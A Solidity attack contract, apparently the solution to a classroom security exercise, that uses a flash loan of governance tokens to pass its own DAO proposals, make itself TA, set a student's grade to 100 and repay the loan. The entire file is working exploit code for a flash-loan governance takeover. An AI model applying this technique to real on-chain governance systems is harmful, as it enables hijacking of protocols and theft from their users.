// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "./interfaces/IAttacker.sol";
import "./interfaces/IGovernanceDAO.sol";
import "./interfaces/ILendingPool.sol";

contract Attacker is IAttacker {
    ILendingPool public immutable lendingPool;
    IGovernanceDAO public immutable dao;
    IERC20 public immutable governanceToken;

    // Set in attack(), read in onFlashLoan()
    address private student;

    constructor(address _lendingPool, address _dao, address _governanceToken) {
        lendingPool = ILendingPool(_lendingPool);
        dao = IGovernanceDAO(_dao);
        governanceToken = IERC20(_governanceToken);
    }

    function attack() external {
        student = msg.sender;
        uint256 amount = governanceToken.balanceOf(address(lendingPool));
        lendingPool.flashLoan(amount);
    }

    function onFlashLoan(uint256 amount) external {
        require(msg.sender == address(lendingPool), "Not lending pool");

        // Delegate our flash-loaned balance to ourselves: exceeds quorum
        dao.delegate(address(this));

        // Proposal 0: make this contract the TA
        bytes memory makeAttackerTA = abi.encodeWithSignature("setTA(address)", address(this));
        uint256 p0 = dao.propose("Make attacker TA", address(dao), makeAttackerTA);
        dao.vote(p0);
        dao.execute(p0);

        // We are now the TA — set the student's grade
        dao.setGrade(student, 100);

        // Proposal 1: transfer TA role to the student EOA
        bytes memory makeStudentTA = abi.encodeWithSignature("setTA(address)", student);
        uint256 p1 = dao.propose("Make student TA", address(dao), makeStudentTA);
        dao.vote(p1);
        dao.execute(p1);

        // Repay the flash loan
        governanceToken.transfer(address(lendingPool), amount);
    }
}
